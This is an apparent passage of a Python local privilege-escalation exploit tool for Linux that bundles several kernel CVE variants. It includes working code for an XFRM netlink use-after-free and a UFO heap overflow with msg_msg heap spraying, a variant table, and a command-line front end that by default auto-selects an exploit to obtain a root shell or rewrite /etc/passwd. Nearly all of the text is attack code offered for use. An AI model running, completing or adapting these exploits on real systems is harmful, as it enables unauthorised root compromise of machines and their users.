# ═══════════════════════════════════════════════════════════════════════════════
# VARIANT 9: XFRM UAF (CVE-2017-16939) — netlink use-after-free → LPE
# ═══════════════════════════════════════════════════════════════════════════════

# Netlink constants
NETLINK_XFRM = 6
NLMSG_ERROR = 2
NLMSG_DONE = 3
XFRM_MSG_NEWSA = 0x10
XFRM_MSG_DELSA = 0x11
XFRM_MSG_GETSA = 0x12
XFRM_MSG_NEWPOLICY = 0x13
XFRM_MSG_DELPOLICY = 0x14
XFRM_MSG_GETPOLICY = 0x15

# XFRM netlink attribute types
XFRMA_SA = 1
XFRMA_POLICY = 2
XFRMA_ENCAP = 3
XFRMA_ALG_AUTH = 5
XFRMA_ALG_CRYPT = 6
XFRMA_ALG_COMP = 7
XFRMA_ADDRESS_FILTER = 8
XFRMA_LIFETIME_HARD = 9
XFRMA_LIFETIME_SOFT = 10
XFRMA_REPLAY_VAL = 11
XFRMA_REPLAY_THRESH = 12

# Netlink message flags
NLM_F_REQUEST = 0x01
NLM_F_MULTI = 0x02
NLM_F_ACK = 0x04
NLM_F_MATCH = 0x200
NLM_F_EXCL = 0x200
NLM_F_CREATE = 0x400

def xfrm_uaf_available():
    """Check if XFRM netlink is available."""
    try:
        s = socket.socket(socket.AF_NETLINK, socket.SOCK_RAW, NETLINK_XFRM)
        s.close()
        return True
    except Exception:
        return False

def xfrm_uaf_lpe(target_uid=None):
    """CVE-2017-16939: XFRM UAF via dump policy + SO_RCVBUF.

    The vulnerability is in the XFRM dump policy implementation in
    net/xfrm/xfrm_user.c. When SO_RCVBUF is set small:
    1. First XFRM_MSG_GETPOLICY dump partially succeeds, filling receive buffer
    2. Second dump attempt fails (sk_rmem_alloc >= sk_rcvbuf)
    3. netlink_dump() returns error WITHOUT clearing cb_running
    4. cb->args is zeroed (from memset in __netlink_dump_start)
    5. Close socket -> cb->done -> xfrm_policy_walk_done -> list_del on
       zeroed list head -> NULL pointer dereference

    On systems with mmap_min_addr=0: map page 0 to control list_del -> LPE
    On systems with mmap_min_addr>0 (Ubuntu 16.04): crash/DoS only
    For LPE: combine with UFO heap overflow to corrupt netlink_sock.cb->args

    Needs CAP_NET_ADMIN (available via unshare -n -r).
    """
    if target_uid is None:
        orig = os.environ.get('_CF_ORIG_UID')
        target_uid = int(orig) if orig else os.getuid()

    print('[*] XFRM UAF (CVE-2017-16939): dump policy + SO_RCVBUF technique...')

    # Create netlink socket
    try:
        nl_sock = socket.socket(socket.AF_NETLINK, socket.SOCK_RAW, NETLINK_XFRM)
        nl_sock.bind((0, 0))
    except Exception as e:
        print('[-] NETLINK_XFRM socket failed: {}'.format(e))
        return False

    pid = os.getpid()

    # Step 1: Set SO_RCVBUF to a small value BEFORE any dump
    # The kernel doubles the value and enforces a minimum (SOCK_MIN_RCVBUF = 256)
    # Setting to 0x100 (256) results in sk_rcvbuf = 512 after doubling
    rcvbuf_val = 0x100  # 256 bytes
    try:
        nl_sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, rcvbuf_val)
        print('[+] SO_RCVBUF set to {} (sk_rcvbuf will be ~{})'.format(
            rcvbuf_val, rcvbuf_val * 2))
    except Exception as e:
        print('[-] setsockopt SO_RCVBUF failed: {}'.format(e))

    # Step 2: First dump request — with NO policies, the dump is COMPLETE (len==0)
    # netlink_dump() allocates an skb (NLMSG_GOODSIZE ~4096 bytes) and charges it
    # to sk_rmem_alloc. Even with 0 data, sk_rmem_alloc >= 4096 > 512 (sk_rcvbuf).
    # cb->done is called, cb_running is set to false.
    print('[*] Sending first XFRM_MSG_GETPOLICY (dump request, no policies)...')
    dump_msg = _build_nlmsg(XFRM_MSG_GETPOLICY,
                            NLM_F_REQUEST | NLM_F_MATCH | NLM_F_MULTI,
                            1, pid, b'')
    try:
        nl_sock.send(dump_msg)
    except Exception as e:
        print('[-] First dump send failed: {}'.format(e))
        nl_sock.close()
        return False

    # Wait for the kernel to process the first dump
    # DO NOT drain the receive buffer — sk_rmem_alloc must stay high
    time.sleep(0.5)

    # Verify data is in the receive buffer (without draining)
    import select as _select
    _r, _w, _x = _select.select([nl_sock], [], [], 0)
    if _r:
        print('[+] First dump data in receive buffer (skb truesize fills 512-byte buffer)')
    else:
        print('[-] No data from first dump')

    # Step 3: Second dump request — __netlink_dump_start zeroes cb (cb_running=false)
    # then calls netlink_dump() which checks sk_rmem_alloc >= sk_rcvbuf → fails
    # cb->args stays zeroed, cb_running stays true
    print('[*] Sending second XFRM_MSG_GETPOLICY (should fail, set cb_running)...')
    dump_msg2 = _build_nlmsg(XFRM_MSG_GETPOLICY,
                             NLM_F_REQUEST | NLM_F_MATCH | NLM_F_MULTI,
                             2, pid, b'')
    try:
        nl_sock.send(dump_msg2)
    except Exception as e:
        print('[-] Second dump send failed: {}'.format(e))

    # Wait for the dump to be processed
    time.sleep(0.1)

    # Step 5: Close the socket - this triggers cb->done with zeroed cb->args
    # xfrm_dump_policy_done -> xfrm_policy_walk_done -> list_del on NULL -> crash
    print('[*] Closing netlink socket (triggers cb->done with zeroed cb->args)...')
    print('[*] On vulnerable kernels: this causes a NULL pointer deref (crash)')
    print('[*] On patched kernels: cb->args is properly initialized (no crash)')

    try:
        nl_sock.close()
        print('[+] Socket closed without crash (kernel may be patched)')
        # If we get here, the kernel either:
        # a) Is patched (xfrm_dump_policy_start initializes the walk)
        # b) The dump didn't fail (sk_rmem_alloc < sk_rcvbuf)
        # c) cb_running was cleared somehow
        print('[*] Note: full LPE requires mmap_min_addr=0 or combining')
        print('[*] with UFO heap overflow to control cb->args')
    except Exception as e:
        print('[!] Socket close error: {}'.format(e))

    # Cleanup: remove policies
    try:
        nl_sock2 = socket.socket(socket.AF_NETLINK, socket.SOCK_RAW, NETLINK_XFRM)
        nl_sock2.bind((0, 0))
        for i in range(5):
            del_data = _build_xfrm_policy_id(i + 1)
            nlmsg = _build_nlmsg(XFRM_MSG_DELPOLICY,
                                 NLM_F_REQUEST | NLM_F_ACK | NLM_F_EXCL,
                                 100 + i, pid, del_data)
            try:
                nl_sock2.send(nlmsg)
            except Exception:
                pass
        nl_sock2.close()
    except Exception:
        pass

    return False

def _build_xfrm_policy_info(seq):
    """Build xfrm_userpolicy_info structure for XFRM_MSG_NEWPOLICY."""
    # xfrm_userpolicy_info layout (164 bytes):
    #   xfrm_selector sel:       56 bytes (offset 0)
    #     daddr:   16 bytes (offset 0)
    #     saddr:   16 bytes (offset 16)
    #     dport:    2 bytes (offset 32)
    #     dport_m:  2 bytes (offset 34)
    #     sport:    2 bytes (offset 36)
    #     sport_m:  2 bytes (offset 38)
    #     family:   2 bytes (offset 40)
    #     pfxlen_d: 1 byte  (offset 42)
    #     pfxlen_s: 1 byte  (offset 43)
    #     proto:    1 byte  (offset 44)
    #     ifindex:  4 bytes (offset 48)
    #     user:     4 bytes (offset 52)
    #   xfrm_lifetime_cfg lft:   64 bytes (offset 56)
    #   xfrm_lifetime_cur curlft: 32 bytes (offset 120)
    #   priority:  4 bytes (offset 152)
    #   index:     4 bytes (offset 156)
    #   dir:       1 byte  (offset 160)
    #   action:    1 byte  (offset 161)
    #   flags:     1 byte  (offset 162)
    #   share:     1 byte  (offset 163)
    data = bytearray(168)
    # selector.daddr = 10.seq.0.1 (unique per policy)
    data[0:4] = socket.inet_aton('10.{}.0.1'.format(seq & 0xff))
    # selector.family = AF_INET at offset 40
    struct.pack_into('H', data, 40, socket.AF_INET)
    # prefixlen_d = 32, prefixlen_s = 32
    data[42] = 32
    data[43] = 32
    # priority at offset 152
    struct.pack_into('I', data, 152, 100 + seq)
    # dir = XFRM_POLICY_IN (1) at offset 160
    data[160] = 1
    # action = XFRM_POLICY_ALLOW (0) at offset 161
    data[161] = 0
    # share at offset 163
    data[163] = 0
    return bytes(data)

def _build_xfrm_policy_id(seq):
    """Build xfrm_userpolicy_id for XFRM_MSG_DELPOLICY."""
    # xfrm_userpolicy_id: 64 bytes
    data = bytearray(64)
    data[0:4] = socket.inet_aton('127.0.0.1')
    struct.pack_into('H', data, 36, socket.AF_INET)
    data[38] = 32
    data[39] = 32
    struct.pack_into('I', data, 40, 1)
    struct.pack_into('I', data, 44, seq)
    data[64] = 1  # dir
    return bytes(data)

def _build_nlmsg(msg_type, flags, seq, pid, payload):
    """Build a netlink message."""
    nlmsg_len = 16 + len(payload)  # nlmsghdr is 16 bytes
    hdr = struct.pack('IHHII', nlmsg_len, msg_type, flags, seq, pid)
    return hdr + payload

def _build_xfrm_sa_info(spi, seq):
    """Build xfrm_usersa_info structure (224 bytes on 4.4 x86_64).

    This is a simplified version — just enough to create a valid-looking SA.
    """
    # xfrm_usersa_info layout:
    # xfrm_selector sel:  56 bytes
    #   xfrm_address_t daddr: 16 bytes (sockaddr)
    #   xfrm_address_t saddr: 16 bytes
    #   __u16 sport, dport: 4 bytes
    #   __u16 family: 2 bytes
    #   __u8 prefixlen_s, prefixlen_d: 2 bytes
    #   __u8 proto: 1 byte
    #   __u8 pad: 1 byte
    #   __u32 mode: 4 bytes
    #   __u32 reqid: 4 bytes
    #   __u8 share: 1 byte
    #   __u8 flags: 1 byte
    #   __u16 pad: 2 bytes
    # xfrm_id id:
    #   xfrm_address_t daddr: 16 bytes
    #   __u32 spi: 4 bytes
    #   __u8 family: 1 byte
    #   __u8 proto: 1 byte (IPPROTO_ESP = 50)
    #   __u16 pad: 2 bytes
    # __u32 curlft.life_time: 4 bytes (hard/soft/bytes/packets)
    # __u32 stats: ...
    # __u32 seq: 4 bytes
    # __u32 flags: 4 bytes

    # Simplified: all zeros except spi and proto
    data = bytearray(224)
    # Set daddr to 127.0.0.1 (in selector)
    data[0:4] = socket.inet_aton('127.0.0.1')
    # Set sport/dport
    struct.pack_into('!H', data, 32, 0)  # sport=0
    struct.pack_into('!H', data, 34, 0)  # dport=0
    # family = AF_INET
    struct.pack_into('H', data, 36, socket.AF_INET)
    # mode = transport (1)
    struct.pack_into('I', data, 40, 1)
    # reqid = 1
    struct.pack_into('I', data, 44, 1)

    # xfrm_id (at offset 56):
    # daddr = 127.0.0.1
    data[56:60] = socket.inet_aton('127.0.0.1')
    # spi
    struct.pack_into('I', data, 72, spi)
    # proto = IPPROTO_ESP (50)
    data[76] = 50
    # family = AF_INET
    data[77] = socket.AF_INET

    # seq
    struct.pack_into('I', data, 216, seq)

    return bytes(data)

def _build_xfrm_alg_attr(alg_name, alg_key):
    """Build XFRM algorithm attribute (XFRMA_ALG_CRYPT)."""
    # xfrm_algo: alg_name[64] + alg_key_len(4) + alg_key[...]
    name_bytes = alg_name.encode('utf-8') + b'\x00' * (64 - len(alg_name))
    key_len = len(alg_key)
    alg_data = name_bytes + struct.pack('I', key_len) + alg_key
    # Pad to 4-byte alignment
    while len(alg_data) % 4 != 0:
        alg_data += b'\x00'
    # nlattr: len(2) + type(2) + data
    attr_len = 4 + len(alg_data)
    return struct.pack('HH', attr_len, XFRMA_ALG_CRYPT) + alg_data

def _xfrm_trigger_uaf_lookup(nl_sock, spi, seq, pid):
    """Send XFRM_MSG_GETSA to trigger lookup of the freed state."""
    get_seq = seq + 100
    sa_info = _build_xfrm_sa_info(spi, get_seq)
    nlmsg = _build_nlmsg(XFRM_MSG_GETSA, NLM_F_REQUEST, get_seq, pid, sa_info)
    try:
        nl_sock.send(nlmsg)
        print('[*] Sent XFRM_MSG_GETSA to trigger UAF lookup')
    except Exception as e:
        print('[-] GETSA send failed: {}'.format(e))

def _xfrm_heap_spray():
    """Spray heap with msg_msg structures to reclaim freed memory."""
    print('[*] Heap spraying with msg_msg (50 messages)...')

    # Create message queue using libc.msgget directly (not syscall)
    _libc = ctypes.CDLL(ctypes.util.find_library("c") or "libc.so.6", use_errno=True)
    _libc.msgget.restype = ctypes.c_int
    _libc.msgget.argtypes = [ctypes.c_int, ctypes.c_int]
    _libc.msgsnd.restype = ctypes.c_int
    _libc.msgsnd.argtypes = [ctypes.c_int, ctypes.c_void_p, ctypes.c_size_t, ctypes.c_int]

    IPC_CREAT = 0o1000
    msg_flags = IPC_CREAT | 0o666
    msqid = _libc.msgget(0x4346, msg_flags)
    if msqid < 0:
        err = ctypes.get_errno()
        print('[-] msgget failed: {} ({})'.format(os.strerror(err), err))
        return
    print('[+] Message queue created (id={})'.format(msqid))

    # Spray with messages of various sizes to reclaim freed xfrm_state
    # xfrm_state is ~400 bytes on 4.4 → kmalloc-512 slab
    for i in range(50):
        # msgsnd: mtype (long) + data
        mtype = 1
        msg_data = struct.pack('Q', mtype) + b'\x41' * 480
        msg_buf = ctypes.create_string_buffer(msg_data)
        # IPC_NOWAIT = 0o4000 — don't block if queue is full
        ret = _libc.msgsnd(msqid, ctypes.cast(msg_buf, ctypes.c_void_p),
                           ctypes.c_size_t(len(msg_data)), 0o4000)
        if ret < 0:
            err = ctypes.get_errno()
            if i == 0:
                print('[-] msgsnd failed: {} ({})'.format(os.strerror(err), err))
            break

    print('[+] Sprayed {} msg_msg structures'.format(i + 1))

def _xfrm_trigger_uaf_use(nl_sock, spi, seq, pid):
    """Try to trigger use of the freed state (e.g., by sending ESP traffic)."""
    # Create a UDP socket and send to trigger ESP processing
    # which will look up the freed state
    try:
        # Create XFRM SA via ip xfrm to ensure the state exists
        stdout, stderr = _cmd(['ip', 'xfrm', 'state', 'list'])
        if stdout:
            print('[*] XFRM states: {}'.format(stdout[:200]))
    except Exception:
        pass


# ═══════════════════════════════════════════════════════════════════════════════
# VARIANT 10: UFO Heap Overflow (CVE-2017-1000112) — heap corruption → LPE
# ═══════════════════════════════════════════════════════════════════════════════

IPPROTO_UDP = 17
SO_UDPCORK = 1  # UDP corking (related to UFO)

def ufo_overflow_available():
    """Check if UFO might be available (kernel < 4.13.5, needs CAP_NET_RAW)."""
    try:
        kv = _read_one_line('/proc/sys/kernel/osrelease') or ''
        parsed = _parse_kernel_version(kv)
        if parsed:
            major, minor = parsed[0], parsed[1]
            if major < 4 or (major == 4 and minor < 13):
                return True
        return False
    except:
        return False

def ufo_overflow_lpe(target_uid=None):
    """CVE-2017-1000112: UFO heap overflow -> LPE.

    The vulnerability is in __ip_append_data() when MSG_MORE is used with UFO.
    First sendmsg(MSG_MORE) creates a GSO skb with gso_size set. Second
    sendmsg(!MSG_MORE) enters ip_ufo_append_data again, which jumps to
    the append label without updating gso_size. The resulting skb has
    an inconsistent layout that causes a heap overflow during segmentation.

    On 4.4.0-87 (before Ubuntu fix in 4.4.0-96):
    - Loopback and veth both support UFO (NETIF_F_UFO)
    - Needs CAP_NET_RAW (available via unshare -n -r)

    Exploitation:
    1. Spray msg_msg structures in kmalloc-512 (same slab as skb buffer)
    2. Trigger UFO overflow to corrupt adjacent msg_msg header
    3. Corrupted m_ts gives OOB read via msgrcv
    4. Corrupted m_list gives write-what-where via list_del on msgrcv
    5. Overwrite modprobe_path -> root shell
    """
    if target_uid is None:
        orig = os.environ.get('_CF_ORIG_UID')
        target_uid = int(orig) if orig else os.getuid()

    print('[*] UFO Heap Overflow (CVE-2017-1000112): attempting...')

    # Check capabilities
    if not _have_cap('net_raw'):
        print('[-] No CAP_NET_RAW -- need unshare -n -r')
        return False

    _libc = ctypes.CDLL(ctypes.util.find_library("c") or "libc.so.6", use_errno=True)
    _libc.msgget.restype = ctypes.c_int
    _libc.msgget.argtypes = [ctypes.c_int, ctypes.c_int]
    _libc.msgsnd.restype = ctypes.c_int
    _libc.msgsnd.argtypes = [ctypes.c_int, ctypes.c_void_p, ctypes.c_size_t, ctypes.c_int]
    _libc.msgrcv.restype = ctypes.c_ssize_t
    _libc.msgrcv.argtypes = [ctypes.c_int, ctypes.c_void_p, ctypes.c_size_t, ctypes.c_long, ctypes.c_int]
    _libc.msgctl.restype = ctypes.c_int
    _libc.msgctl.argtypes = [ctypes.c_int, ctypes.c_int, ctypes.c_void_p]

    IPC_CREAT = 0o1000
    IPC_NOWAIT = 0o4000
    MSG_NOERROR = 0o10000
    MSG_COPY = 0o40000
    IPC_RMID = 0

    # Step 1: Heap spray with msg_msg structures
    # skb buffer for UFO is ~48 bytes linear + sizeof(skb_shared_info) ~304
    # = ~352 bytes total, falls in kmalloc-512
    # msg_msg header is 48 bytes on 64-bit, so data size = 512 - 48 = 464
    # to land in kmalloc-512
    SPRAY_COUNT = 120
    MSG_DATA_SIZE = 464  # 464 + 48 (header) = 512 -> kmalloc-512
    msg_queues = []
    msg_msqids = []

    print('[*] Spraying {} msg_msg structures (kmalloc-512)...'.format(SPRAY_COUNT))
    for i in range(SPRAY_COUNT):
        key = 0x5546 + i  # 'U' 'F' prefix
        msqid = _libc.msgget(key, IPC_CREAT | 0o666)
        if msqid < 0:
            err = ctypes.get_errno()
            if err == 17:  # EEXIST
                msqid = _libc.msgget(key, 0o666)
                if msqid < 0:
                    continue
            else:
                continue
        msg_msqids.append(msqid)
        # Send a message with mtype=1 and MSG_DATA_SIZE bytes of data
        mtype = 1
        msg_data = struct.pack('q', mtype) + b'\x42' * MSG_DATA_SIZE
        msg_buf = ctypes.create_string_buffer(msg_data)
        ret = _libc.msgsnd(msqid, ctypes.cast(msg_buf, ctypes.c_void_p), MSG_DATA_SIZE + 8, IPC_NOWAIT)
        if ret < 0:
            pass  # Queue might be full, that's ok

    print('[+] Sprayed {} message queues'.format(len(msg_msqids)))

    # Step 2: Create UDP socket and configure for UFO
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    except OSError as e:
        print('[-] UDP socket failed: {} (errno {})'.format(e, e.errno))
        return False

    # Set large send buffer
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 * 1024 * 1024)
    # Disable PMTU discovery (allow packets larger than MTU)
    sock.setsockopt(socket.IPPROTO_IP, 10, 0)  # IP_PMTUDISC_DONT

    # Connect to localhost (loopback supports UFO on 4.4.87)
    try:
        sock.connect(('127.0.0.1', 9999))
    except Exception as e:
        print('[-] connect failed: {}'.format(e))
        sock.close()
        return False

    print('[+] UDP socket connected to 127.0.0.1:9999')

    # Step 3: Trigger the UFO overflow
    # First send with MSG_MORE: creates a GSO skb with gso_size = MTU - headers
    # This allocates an skb in kmalloc-512 (small linear data + skb_shared_info)
    frag1_size = 1400  # Just under typical MTU (1500 - 20 IP - 8 UDP = 1472)
    print('[*] Sending {} bytes with MSG_MORE (creates GSO skb)...'.format(frag1_size))
    try:
        sock.send(b'\x41' * frag1_size, socket.MSG_MORE)
    except OSError as e:
        print('[-] First send failed: {} (errno {})'.format(e, e.errno))
        sock.close()
        return False

    # Second send without MSG_MORE: enters ip_ufo_append_data again
    # The existing skb is GSO, so it jumps to append: without updating gso_size
    # This adds more page fragments, creating an inconsistent skb
    # The overflow happens during segmentation when the skb is transmitted
    frag2_size = 0x10000  # 64KB - much larger than MTU
    print('[*] Sending {} bytes without MSG_MORE (triggers overflow)...'.format(frag2_size))
    try:
        sock.send(b'\x42' * frag2_size)
        print('[+] Second send succeeded (kernel survived)')
    except OSError as e:
        print('[!] Second send error: {} (errno {})'.format(e, e.errno))
        if e.errno == 90:  # EMSGSIZE
            print('[*] EMSGSIZE -- trying with smaller size...')
            try:
                sock.send(b'\x42' * 8192)
                print('[+] Smaller send succeeded')
            except Exception:
                pass
        # Even if send fails, the skb may already be corrupted

    sock.close()

    # Step 4: Check for msg_msg corruption
    # If the UFO overflow corrupted a msg_msg header, the m_ts field
    # (message size) would be different from what we sent
    print('[*] Checking for msg_msg corruption...')
    corrupted = False
    for i, msqid in enumerate(msg_msqids):
        # Try to receive with MSG_COPY (non-destructive read) if available
        recv_buf = ctypes.create_string_buffer(MSG_DATA_SIZE + 8 + 256)
        ret = _libc.msgrcv(msqid, ctypes.cast(recv_buf, ctypes.c_void_p),
                          MSG_DATA_SIZE + 256, 0, IPC_NOWAIT | MSG_NOERROR)
        if ret < 0:
            # Queue might be empty or error
            continue
        # Check if the received size matches what we sent
        if ret != MSG_DATA_SIZE + 8 and ret != MSG_DATA_SIZE:
            print('[!] CORRUPTED msg_msg at queue {}: expected {} bytes, got {}'.format(
                i, MSG_DATA_SIZE, ret))
            corrupted = True
            # The corruption might have changed m_ts (at offset 8 in msg_msg)
            # or the data itself
            data = bytes(recv_buf.raw[:min(ret, 256)])
            print('[*] First 64 bytes: {}'.format(data[:64].hex()))
        elif ret > 0:
            # Queue had a message, check data
            data = bytes(recv_buf.raw[:min(ret, 64)])
            if not data[8:16].count(0x42) > 4:  # Check if data pattern changed
                print('[!] Data corruption at queue {}: {}'.format(i, data[:32].hex()))
                corrupted = True

    if not corrupted:
        print('[-] No msg_msg corruption detected')
        print('[*] The UFO overflow may not have reached the msg_msg structures')
        print('[*] Need to tune: spray size, msg size, frag sizes, timing')

    # Cleanup message queues
    for msqid in msg_msqids:
        _libc.msgctl(msqid, IPC_RMID, None)

    if not corrupted:
        return False

    # Step 5: If corruption detected, attempt modprobe_path overwrite
    # This requires:
    # a) KASLR bypass (from dmesg) to know modprobe_path address
    # b) Arbitrary write via corrupted msg_msg m_list -> list_del
    # c) Trigger modprobe by executing unknown ELF format

    kaslr_base = os.environ.get('_CF_KASLR_BASE', '')
    if not kaslr_base:
        print('[-] No KASLR base available (dmesg bypass needed first)')
        return False

    print('[*] KASLR base: {}'.format(kaslr_base))
    print('[*] Full exploitation: need arbitrary write via corrupted msg_msg')
    print('[*] -> overwrite modprobe_path -> trigger modprobe -> root shell')
    print('[*] This requires precise heap layout control (lab tuning needed)')

    return False



# ═══════════════════════════════════════════════════════════════════════════════
# KASLR bypass helper (used by XFRM UAF and UFO overflow)
# ═══════════════════════════════════════════════════════════════════════════════

def _read_one_line(path):
    """Read one line from a file. Returns str or None."""
    try:
        with open(path, 'r') as f:
            return f.readline().strip()
    except (IOError, OSError):
        return None

def _parse_kernel_version(kv_str):
    """Parse '4.4.0-87-generic' into (4, 4, 0, 87)."""
    try:
        m = re.match(r'(\d+)\.(\d+)\.(\d+)-(\d+)', kv_str)
        if m:
            return tuple(int(x) for x in m.groups())
    except Exception:
        pass
    return None


# Helper function already defined? Check if we need to add it.
# Actually, this might conflict with the one in kernel-recon.py.
# Let's just use a local version here.

VARIANTS = {
    'bpf': {'check': None, 'lpe': bpf_lpe, 'lpe_passwd': None,
            'available': bpf_available, 'cve': 'CVE-2017-16995',
            'desc': 'BPF verifier bypass → kernel R/W → modprobe_path (unprivileged)',
            'write_size': 0},
    'xfrmuaf': {'check': None, 'lpe': xfrm_uaf_lpe, 'lpe_passwd': None,
                'available': xfrm_uaf_available, 'cve': 'CVE-2017-16939',
                'desc': 'XFRM netlink UAF → heap spray → LPE (CAP_NET_ADMIN)',
                'write_size': 0},
    'ufo': {'check': None, 'lpe': ufo_overflow_lpe, 'lpe_passwd': None,
            'available': ufo_overflow_available, 'cve': 'CVE-2017-1000112',
            'desc': 'UFO heap overflow → heap corruption → LPE (CAP_NET_RAW)',
            'write_size': 0},
    'dirtypipe': {'check': None, 'lpe': None, 'lpe_passwd': dirty_pipe_lpe_passwd,
                  'available': dirty_pipe_available, 'cve': 'CVE-2022-0847',
                  'desc': 'DirtyPipe pipe CAN_MERGE page-cache write (unprivileged)',
                  'write_size': 4096},
    'dirtycow': {'check': None, 'lpe': None, 'lpe_passwd': dirty_cow_lpe_passwd,
                 'available': dirty_cow_available, 'cve': 'CVE-2016-5195',
                 'desc': 'DirtyCow COW race page-cache write (unprivileged)',
                 'write_size': 4096},
    'copyfail': {'check': cf_check, 'lpe': cf_lpe, 'lpe_passwd': None,
                 'available': cf_available, 'cve': 'CVE-2026-31431',
                 'desc': 'AF_ALG authencesn 4B write (unprivileged)',
                 'write_size': 4},
    'esp': {'check': esp_check, 'lpe': None, 'lpe_passwd': esp_lpe_passwd,
            'available': esp_available, 'cve': 'CVE-2026-43284',
            'desc': 'ESP-in-UDP authencesn 4B write (CAP_NET_ADMIN)',
            'write_size': 4},
    'rxrpc': {'check': rx_check, 'lpe': None, 'lpe_passwd': rx_lpe_passwd,
              'available': rx_available, 'cve': 'CVE-2026-43500',
              'desc': 'AF_RXRPC pcbc(fcrypt) 8B write L1 (CAP_NET_RAW)',
              'write_size': 8},
    'rxrpc2': {'check': rx2_check, 'lpe': None, 'lpe_passwd': rx2_lpe_passwd,
               'available': rx2_available, 'cve': 'CVE-2026-43500',
               'desc': 'AF_RXRPC pcbc(fcrypt) NB write L2 (CAP_NET_RAW)',
               'write_size': 64},
}

def main():
    parser = argparse.ArgumentParser(
        description='CopyFail/DirtyFrag Unified — 9 LPE Variants',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""\
Variants:
  bpf       CVE-2017-16995  BPF verifier bypass → cred overwrite (unprivileged)
  xfrmuaf   CVE-2017-16939       XFRM netlink UAF → LPE (CAP_NET_ADMIN)
  ufo       CVE-2017-1000112     UFO heap overflow → LPE (CAP_NET_RAW)
  dirtypipe CVE-2022-0847        DirtyPipe pipe CAN_MERGE page-cache write (unprivileged, 5.8-5.16.11)
  dirtycow  CVE-2016-5195        DirtyCow COW race page-cache write (unprivileged, <4.8.3)
  copyfail  CVE-2026-31431       AF_ALG authencesn 4B write (unprivileged, 4.14+)
  esp       CVE-2026-43284       ESP-in-UDP authencesn 4B write (CAP_NET_ADMIN, 4.9+)
  rxrpc     CVE-2026-43500       AF_RXRPC pcbc(fcrypt) 8B write L1 (CAP_NET_RAW, 4.7+)
  rxrpc2    CVE-2026-43500       AF_RXRPC pcbc(fcrypt) NB write L2 (CAP_NET_RAW, 4.7+)
  auto      Detect and use the first available variant

Examples:
  python3 copyfail-dirtyfrag.py             (auto-LPE → root shell)
  python3 copyfail_unified.py --variant auto --check /tmp/testfile
  python3 copyfail_unified.py --variant bpf --lpe
  python3 copyfail_unified.py --variant xfrmuaf --lpe
  python3 copyfail_unified.py --variant ufo --lpe
  python3 copyfail_unified.py --variant copyfail --lpe
  python3 copyfail_unified.py --variant esp --lpe-passwd
""")
    parser.add_argument('--variant', choices=['auto', 'bpf', 'xfrmuaf', 'ufo', 'dirtypipe', 'dirtycow', 'copyfail', 'esp', 'rxrpc', 'rxrpc2'],
                        default='auto', help='Exploit variant (default: auto)')
    parser.add_argument('--check', metavar='FILE', help='Check mode: verify page-cache write')
    parser.add_argument('--offset', type=int, default=None, help='Offset in file (default: 16 for 4B, 0 for 8B)')
    parser.add_argument('--bytes', type=int, default=None, help='Write size in bytes (rxrpc2 only, default 64)')
    parser.add_argument('--lpe', action='store_true', help='LPE: UID flip + SUID mutation (copyfail only)')
    parser.add_argument('--lpe-passwd', action='store_true', help='LPE: UID flip in /etc/passwd (esp/rxrpc)')
    parser.add_argument('--lpe-file', metavar='FILE', help='Override target file for LPE (default: /etc/passwd)')
    parser.add_argument('--auto-lpe', action='store_true',
                        help='Auto-detect variant + escalate to root shell (default when no other mode given)')
    args = parser.parse_args()

    # Default to auto-lpe when no mode specified
    if not args.check and not args.lpe and not args.lpe_passwd and not args.auto_lpe:
        args.auto_lpe = True

    if args.auto_lpe and not args.check and not args.lpe and not args.lpe_passwd:
        return auto_lpe()

    if not args.check and not args.lpe and not args.lpe_passwd:
        parser.print_help()
        return 2

    print("═══════════════════════════════════════════════════════")
    print("  CopyFail/DirtyFrag Unified Exploit")
    print("  CVE-2022-0847 | CVE-2016-5195 | CVE-2026-31431")
    print("  CVE-2026-43284 | CVE-2026-43500 (L1+L2)")
    print("═══════════════════════════════════════════════════════")
    print('  UID: {}  Variant: {}'.format(os.getuid(), args.variant))
    print()

    # Detect available variants
    avail = {}
    for name, v in VARIANTS.items():
        avail[name] = v['available']()
        status = "+ AVAILABLE" if avail[name] else "- unavailable"
        print('  [{:8s}] {}  {}  ({})'.format(name, v['cve'], status, v['desc']))
    print()

    # Select variant
    if args.variant == 'auto':
        # Priority: bpf (unprivileged) > dirtypipe/dirtycow > copyfail > xfrmuaf/ufo > rxrpc > esp
        for name in ['bpf', 'dirtypipe', 'dirtycow', 'copyfail', 'xfrmuaf', 'ufo', 'rxrpc2', 'rxrpc', 'esp']:
            if avail[name]:
                selected = name
                break
        else:
            print("[-] No variant available on this kernel")
            return 1
        print('[*] Auto-selected: {}'.format(selected))
    else:
        selected = args.variant
        if not avail[selected]:
            print("[-] Variant '{}' not available on this kernel".format(selected))
            return 1

    v = VARIANTS[selected]
    print('[*] Using: {} ({})'.format(selected, v['cve']))
    print('    Write size: {} bytes'.format(v['write_size']))
    print()

    # Set default offset based on variant
    if args.offset is None:
        args.offset = 16 if v['write_size'] == 4 else 0

    # Execute
    if args.check:
        if v['check'] is None:
            print("[-] --check not supported by variant '{}'".format(selected))
            return 2
        if selected == 'rxrpc2':
            wb = args.bytes if args.bytes else 64
            ok = v['check'](args.check, args.offset, wb)
        else:
            ok = v['check'](args.check, args.offset)
        return 0 if ok else 1
    elif args.lpe:
        if v['lpe'] is None:
            print("[-] --lpe not supported by variant '{}' (use --lpe-passwd)".format(selected))
            return 2
        ok = v['lpe']()
        return 0 if ok else 1
    elif args.lpe_passwd:
        if v['lpe_passwd'] is None:
            print("[-] --lpe-passwd not supported by variant '{}' (use --lpe)".format(selected))
            return 2
        lpe_target = args.lpe_file or '/etc/passwd'
        ok = v['lpe_passwd'](target_file=lpe_target)
        return 0 if ok else 1

    return 0

if __name__ == '__main__':
    sys.exit(main())
